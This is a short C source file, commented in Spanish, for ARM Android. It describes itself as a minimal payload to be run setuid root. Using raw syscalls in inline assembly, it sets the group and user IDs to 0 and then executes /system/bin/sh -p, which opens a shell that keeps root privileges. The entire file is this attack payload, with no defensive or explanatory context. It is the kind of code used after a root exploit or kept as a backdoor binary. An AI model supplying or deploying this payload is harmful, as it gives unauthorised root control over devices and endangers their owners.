/* Payload minimo: se ejecuta como setuid root y lanza /system/bin/sh -p */
#define SYS_EXECVE   11
#define SYS_EXIT     1
#define SYS_SETUID32 213
#define SYS_SETGID32 214

static long sc(long n, long a, long b, long c)
{
    register long r7 __asm__("r7") = n;
    register long r0 __asm__("r0") = a;
    register long r1 __asm__("r1") = b;
    register long r2 __asm__("r2") = c;
    __asm__ volatile("svc #0" : "+r"(r0) : "r"(r7), "r"(r1), "r"(r2) : "memory");
    return r0;
}

void _start(void)
{
    static char p_sh[]  = "/system/bin/sh";
    static char a0[]    = "sh";
    static char a1[]    = "-p";
    static char e0[]    = "PATH=/sbin:/vendor/bin:/system/sbin:/system/bin:/system/xbin";
    char *argv[] = { a0, a1, 0 };
    char *envp[] = { e0, 0 };

    sc(SYS_SETGID32, 0, 0, 0);
    sc(SYS_SETUID32, 0, 0, 0);
    sc(SYS_EXECVE, (long)p_sh, (long)argv, (long)envp);
    sc(SYS_EXIT, 1, 0, 0);
    for (;;)
        ;
}
